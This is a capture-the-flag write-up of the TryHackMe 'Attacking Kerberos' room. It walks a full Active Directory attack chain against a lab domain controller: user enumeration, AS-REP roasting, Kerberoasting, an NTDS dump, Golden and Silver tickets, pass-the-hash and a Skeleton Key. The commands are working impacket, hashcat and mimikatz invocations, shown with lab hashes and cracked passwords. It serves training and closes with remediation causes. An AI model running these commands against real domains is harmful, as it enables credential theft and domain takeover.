# Attacking Kerberos

Room: https://tryhackme.com/room/attackingkerberos

Author: xG//05t  
Date: June 18, 2026

TryHackMe room walkthrough. Full Kerberos attack chain against a single Windows Server 2019 domain controller, from unauthenticated user enumeration to full domain compromise and persistence.

> **Disclaimer:** This report is for educational purposes only. All work was performed against an authorized, intentionally vulnerable TryHackMe training environment. The techniques described are intended for learning and authorized testing within environments where explicit permission has been granted.

Target: 10.67.133.145  
Domain: CONTROLLER.local  
DC: CONTROLLER-1.CONTROLLER.local

## Summary

The box exposed a standard DC service profile. Kerberos pre-authentication leaks let me enumerate valid users with no credentials. Two accounts had preauth disabled and fell to AS-REP roasting. Both service accounts carried SPNs and fell to Kerberoasting. One service account, `SQLService`, turned out to be local admin on the DC, which gave a remote NTDS dump over DRSUAPI and with it the krbtgt key. From there the Golden, Silver, Pass the Ticket, and Skeleton Key sections were all reachable.

Primary workflow throughout is `impacket` from the attack host. `mimikatz` on-box equivalents are noted where the room expects them, and for Skeleton Key which has no remote equivalent.

## Attack chain

```
Kerbrute      -> 10 valid users, no creds
AS-REP roast  -> admin2, user3 (preauth disabled)
Kerberoast    -> SQLService, HTTPService (SPN accounts)
SQLService    -> local admin on DC (Group Policy Creator Owners)
secretsdump   -> full NTDS via DRSUAPI, krbtgt recovered
Golden/Silver -> forged tickets off krbtgt and service hashes
Skeleton Key  -> in-memory LSASS persistence (on-box mimikatz only)
```

## 1. Enumeration

Recon ran `rustscan` for the fast TCP sweep, piping discovered ports straight into `nmap` for service and script detail.

```bash
rustscan -a 10.67.133.145 --ulimit 5000 -- -n -Pn -sV -sC
```

25 TCP ports open, full domain controller spread.

```
PORT      SERVICE        VERSION
22/tcp    ssh            OpenSSH for_Windows_7.7
53/tcp    domain         Simple DNS Plus
88/tcp    kerberos-sec   Microsoft Windows Kerberos
135/tcp   msrpc          Microsoft Windows RPC
139/tcp   netbios-ssn    Microsoft Windows netbios-ssn
389/tcp   ldap           AD LDAP (Domain: CONTROLLER.local)
445/tcp   microsoft-ds   SMB (signing enabled and required)
464/tcp   kpasswd5       Kerberos password change
593/tcp   ncacn_http     RPC over HTTP 1.0
3268/tcp  ldap           AD Global Catalog
3269/tcp  tcpwrapped     AD Global Catalog over SSL
3389/tcp  ms-wbt-server  RDP (CN=CONTROLLER-1.CONTROLLER.local)
5985/tcp  http           WinRM (Microsoft HTTPAPI 2.0)
9389/tcp  mc-nmf         .NET Message Framing (AD Web Services)
47001/tcp http           WinRM listener
49664+    msrpc          dynamic RPC range
```

The service spread is a textbook domain controller, which set the Kerberos-first approach. The ports that drove the engagement: 88 for the Kerberos attacks, 389/3268 for directory and SID enumeration, 5985 for the WinRM foothold, 445 for the `secretsdump` DRSUAPI pull. SMB signing is enabled and required, so no relay path existed and the chain ran through Kerberos and credential recovery instead.

Host resolution first, since Kerberos breaks on name mismatch.

```bash
echo "10.67.133.145 CONTROLLER.local CONTROLLER-1.CONTROLLER.local CONTROLLER-1" | sudo tee -a /etc/hosts
```

## 2. User enumeration with Kerbrute

`kerbrute` abuses the AS-REQ pre-auth exchange. The KDC answers differently for valid versus invalid usernames, so a username list can be validated with no password and no account lockouts. It does generate 4768 events, so it is not silent.

Grab the room's username list (Cryilllic's Active-Directory-Wordlists):

```bash
wget https://raw.githubusercontent.com/Cryilllic/Active-Directory-Wordlists/refs/heads/master/User.txt
```

```bash
./kerbrute userenum -d CONTROLLER.local --dc CONTROLLER.local User.txt -o valid_users.txt
```

Ten valid accounts returned: `administrator`, `admin1`, `admin2`, `httpservice`, `machine1`, `machine2`, `user1`, `user2`, `user3`, `sqlservice`.

The `-o` flag writes `kerbrute`'s full console output to file, not bare usernames, so clean it before feeding other tools.

```bash
grep 'VALID USERNAME' valid_users.txt | awk '{print $NF}' | cut -d'@' -f1 > users.lst
```

## 3. AS-REP roasting

Any account with "Do not require Kerberos preauthentication" set returns an AS-REP encrypted with the account's key, crackable offline. No credentials needed.

```bash
impacket-GetNPUsers CONTROLLER.local/ -usersfile users.lst -dc-ip 10.67.133.145 -format hashcat -outputfile asrep.hash
```

Two accounts had preauth disabled: `admin2` and `user3`.

Grab the room's password list from the same repo:

```bash
wget https://raw.githubusercontent.com/Cryilllic/Active-Directory-Wordlists/refs/heads/master/Pass.txt
```

```bash
hashcat -m 18200 asrep.hash Pass.txt
```

> **Note on wordlist:** the room ships its passwords in a custom `Pass.txt`. They are not in `rockyou.txt`, so plain `rockyou.txt` exhausts and the room's own file is the answer.

```
user3  -> Password3
admin2 -> P@$$W0rd2
```

## 4. Kerberoasting

Service accounts carry SPNs. Any authenticated user can request a TGS for them, and the ticket is encrypted with the service account's key, crackable offline. `user3:Password3` provided the authenticated foothold.

```bash
impacket-GetUserSPNs CONTROLLER.local/user3:'Password3' -dc-ip 10.67.133.145 -request -outputfile kerberoast.hash
```

Two SPN accounts returned. `SQLService` stood out, it is a member of Group Policy Creator Owners.

```bash
hashcat -m 13100 kerberoast.hash Pass.txt
```

```
SQLService  -> MYPassword123#
HTTPService -> Summer2020
```

## 5. Foothold via SQLService

`SQLService` is local admin on the DC. `nxc` confirms execution rights.

```bash
nxc winrm 10.67.133.145 -u SQLService -p 'MYPassword123#'
# [+] CONTROLLER.local\SQLService:MYPassword123# (Pwn3d!)
```

`admin2` also returned Pwn3d, giving a redundant admin path.

With a shell on the box, `systeminfo` confirms the target profile.

```
Host Name        : CONTROLLER-1
OS               : Windows Server 2019 Standard, Build 17763
OS Config        : Primary Domain Controller
Install Date     : 5/25/2020
Domain           : CONTROLLER.local
System Model     : Xen HVM domU (AWS EC2)
Processor        : Intel64 Family 6 Model 79, ~2300 MHz, 1 vCPU
Physical Memory  : 2,048 MB
Time Zone        : UTC-08:00 Pacific
NIC              : AWS PV Network Device, DHCP, 10.67.133.145
Hotfixes         : KB4514366, KB4512577, KB4512578 (3 total)
```

Two details corroborate the engagement timeline. The 5/25/2020 install date matches the PasswordLastSet stamps on `SQLService` and `HTTPService` from the Kerberoast step, both accounts were provisioned at domain stand-up and never rotated. The patch level froze at three 2019 hotfixes, consistent with a host deliberately left unpatched for the lab.

## 6. Domain SID and full NTDS dump

Pull the domain SID, needed for every forged ticket.

```bash
impacket-lookupsid CONTROLLER.local/user3:'Password3'@10.67.133.145 | grep 'Domain SID'
# S-1-5-21-432953485-3795405108-1502158860
```

Because `SQLService` is local admin on the DC, it inherits the replication rights DRSUAPI needs. `secretsdump` pulls the entire NTDS remotely, no binary dropped on the box.

```bash
impacket-secretsdump CONTROLLER.local/SQLService:'MYPassword123#'@10.67.133.145 -just-dc
```

Key material recovered:

```
krbtgt   NTLM   : 72cd714611b64cd4d5550cd2759db3f6
krbtgt   AES256 : dfb518984a8965ca7504d6d5fb1cbab56d444c58ddff6c193b64fe6b6acf1033
Administrator    : 2777b7fec870e04dda00cd7260f7bee6
SQLService       : cd40c9ed96265531b21fc5b1dafcfb0a
```

This is the domain. krbtgt is the signing key for every Kerberos ticket in the realm.

## 7. Golden Ticket

Forge a TGT as Administrator off the krbtgt key. AES256 is the stealthier primitive, `ticketer` takes it directly.

```bash
impacket-ticketer -aesKey dfb518984a8965ca7504d6d5fb1cbab56d444c58ddff6c193b64fe6b6acf1033 \
  -domain-sid S-1-5-21-432953485-3795405108-1502158860 \
  -domain CONTROLLER.local Administrator

export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass CONTROLLER.local/Administrator@CONTROLLER-1.CONTROLLER.local
```

The Golden Ticket survives an Administrator password reset because krbtgt signs it, and krbtgt is almost never rotated. That is the lesson.

On-box `mimikatz` equivalent the room expects:

```
privilege::debug
lsadump::lsa /inject /name:krbtgt
kerberos::golden /user:Administrator /domain:CONTROLLER.local /sid:S-1-5-21-432953485-3795405108-1502158860 /krbtgt:72cd714611b64cd4d5550cd2759db3f6 /ptt
```

## 8. Silver Ticket

Scoped to one service using the service account hash. Forged offline, never touches the KDC, so it leaves no DC log trail.

```bash
impacket-ticketer -nthash cd40c9ed96265531b21fc5b1dafcfb0a \
  -domain-sid S-1-5-21-432953485-3795405108-1502158860 \
  -domain CONTROLLER.local -spn CIFS/CONTROLLER-1.CONTROLLER.local Administrator
```

`mimikatz` equivalent uses the same golden module with /target and /service swapped in for the service hash instead of krbtgt. Common point of confusion in this room.

## 9. Pass the Ticket

Direct pass-the-hash with the recovered Administrator NTLM is the fastest proof, no forging required.

```bash
impacket-psexec -hashes :2777b7fec870e04dda00cd7260f7bee6 CONTROLLER.local/Administrator@10.67.133.145
# or
evil-winrm -i 10.67.133.145 -u Administrator -H 2777b7fec870e04dda00cd7260f7bee6
```

## 10. Skeleton Key

The one section with no `impacket` equivalent. It patches LSASS in memory on the DC, so it requires an on-box admin shell and `mimikatz`.

```
privilege::debug
misc::skeleton
```

After patching, every domain account accepts the master password `mimikatz` alongside its real password.

```bash
evil-winrm -i 10.67.133.145 -u Administrator -p mimikatz
```

Memory-resident, so it dies on reboot. Persistence during an engagement, not a durable backdoor.

## Tradecraft notes

The `impacket` remote path is the better operational habit. `secretsdump` over DRSUAPI pulls NTDS without dropping a binary that EDR signatures on sight, where uploading `mimikatz` lights up on contact. The room teaches `mimikatz` because it is pedagogically clear, but for a real assessment the remote workflow leaves far less behind.

Root causes across the chain: weak service account passwords (Kerberoast), preauth disabled on privileged accounts (AS-REP), and a service account placed in a privileged group (`SQLService` in Group Policy Creator Owners, local admin on the DC). Any one of the three would have been a finding. Together they collapse the domain.

